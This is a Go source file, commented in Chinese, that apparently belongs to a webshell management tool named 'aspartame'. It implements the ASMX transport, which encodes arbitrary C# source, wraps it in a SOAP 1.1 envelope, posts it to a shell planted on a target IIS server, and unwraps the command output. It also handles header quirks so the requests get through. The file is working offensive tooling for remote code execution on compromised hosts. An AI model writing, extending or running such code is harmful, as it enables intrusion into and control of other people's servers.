// Package asmx 是 ASMX（WebService + SOAP 1.1）shell 的传输封装，
// 对等 Java service/protocol/{AsmxShellProtocol,SoapEnvelope}.java。
//
// 传输形态：POST SOAP 1.1 信封，SOAPAction: "http://tempuri.org/Run"，
// Content-Type: text/xml; charset=utf-8（SOAP 1.2 会被 ASP.NET 以 415 拒绝）。
// 响应：R.Run 里的 Response.Write 内容在 SOAP 信封之前（void WebMethod），需要解包。
package asmx

import (
	"context"
	"strings"

	"aspartame/internal/engine/encryptor"
	"aspartame/internal/engine/proto"
	"aspartame/internal/httpx"
)

// Type 是卡片类型常量。
const Type = "ASMX"

const (
	envelopeHeader = `<?xml version="1.0" encoding="utf-8"?>` +
		`<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" ` +
		`xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" ` +
		`xmlns:xsd="http://www.w3.org/2001/XMLSchema">` +
		`<soap:Body>` +
		`<Run xmlns="http://tempuri.org/">` +
		`<pass>`
	envelopeFooter = `</pass></Run></soap:Body></soap:Envelope>`
)

// Wrap 把 value 包进 SOAP 信封的 <pass>（XML 特殊字符转义；对等 SoapEnvelope.wrap）。
func Wrap(value string) string {
	return envelopeHeader + xmlEscape(value) + envelopeFooter
}

// Unwrap 从 SOAP 响应里取出真实输出（对等 SoapEnvelope.unwrap）：
//  1. 优先 <RunResult>TEXT</RunResult>（WebMethod 有返回值）；
//  2. 否则取信封开始（<?xml / <soap:Envelope / <soap:Body）之前的所有内容（void + Response.Write）；
//  3. 再退到 <RunResponse ...>innerText</RunResponse>；
//  4. 都没有就原样返回。
func Unwrap(soapResponse string) string {
	if soapResponse == "" {
		return ""
	}

	if i := strings.Index(soapResponse, "<RunResult>"); i >= 0 {
		if j := strings.Index(soapResponse[i+len("<RunResult>"):], "</RunResult>"); j >= 0 {
			start := i + len("<RunResult>")
			return soapResponse[start : start+j]
		}
	}

	envelopeStart := -1
	for _, marker := range []string{"<?xml", "<soap:Envelope", "<soap:Body"} {
		if i := strings.Index(soapResponse, marker); i >= 0 && (envelopeStart < 0 || i < envelopeStart) {
			envelopeStart = i
		}
	}
	if envelopeStart > 0 {
		return soapResponse[:envelopeStart]
	}
	if envelopeStart == 0 {
		// 整个响应就是信封 → 没有 Response.Write 内容
		if i := strings.Index(soapResponse, "<RunResponse"); i >= 0 {
			if gt := strings.IndexByte(soapResponse[i:], '>'); gt >= 0 {
				inner := i + gt + 1
				if j := strings.Index(soapResponse[inner:], "</RunResponse>"); j >= 0 {
					return soapResponse[inner : inner+j]
				}
			}
		}
		return ""
	}

	if i := strings.Index(soapResponse, "<RunResponse"); i >= 0 {
		if gt := strings.IndexByte(soapResponse[i:], '>'); gt >= 0 {
			inner := i + gt + 1
			if j := strings.Index(soapResponse[inner:], "</RunResponse>"); j >= 0 {
				return soapResponse[inner : inner+j]
			}
		}
	}
	return soapResponse
}

// SendCode 发送（原始）C# 源码：内部按 encryptor 编码 → 包 SOAP 信封 → POST → 解包。
func SendCode(ctx context.Context, t *proto.Target, rawCsSource, encryptorName string) *httpx.Response {
	encoded := encryptor.EncodeCSSource(rawCsSource, encryptorName)
	return SendEncoded(ctx, t, encoded)
}

// SendEncoded 发送"已编码"的 C# 源码（ASMX 的加密在客户端做，服务端模板只解码）。
func SendEncoded(ctx context.Context, t *proto.Target, encodedCsSource string) *httpx.Response {
	// 用户自定义头里若出现 Content-Type / SOAPAction 一律丢弃，避免 IIS 415（对等 Java 行为）
	headers := map[string]string{}
	for k, v := range t.Headers {
		switch strings.ToLower(k) {
		case "content-type", "soapaction":
			continue
		}
		headers[k] = v
	}
	headers["Content-Type"] = proto.SOAPContentType
	headers["SOAPAction"] = proto.SOAPAction

	resp := t.PostRawWithHeaders(ctx, Wrap(encodedCsSource), headers)
	if resp == nil {
		return nil
	}
	// 用解包后的内容替换 body，保留状态码/耗时
	out := &httpx.Response{
		Status:  resp.Status,
		Body:    Unwrap(resp.Body),
		Raw:     resp.Raw,
		Headers: resp.Headers,
		Elapsed: resp.Elapsed,
		Error:   resp.Error,
	}
	return out
}

// SendRawCode 发送原始 C# 源码（None 编码）。
func SendRawCode(ctx context.Context, t *proto.Target, csSource string) *httpx.Response {
	return SendCode(ctx, t, csSource, "None")
}

func xmlEscape(s string) string {
	var sb strings.Builder
	sb.Grow(len(s) + 16)
	for i := 0; i < len(s); i++ {
		switch c := s[i]; c {
		case '&':
			sb.WriteString("&amp;")
		case '<':
			sb.WriteString("&lt;")
		case '>':
			sb.WriteString("&gt;")
		case '"':
			sb.WriteString("&quot;")
		case '\'':
			sb.WriteString("&apos;")
		default:
			sb.WriteByte(c)
		}
	}
	return sb.String()
}
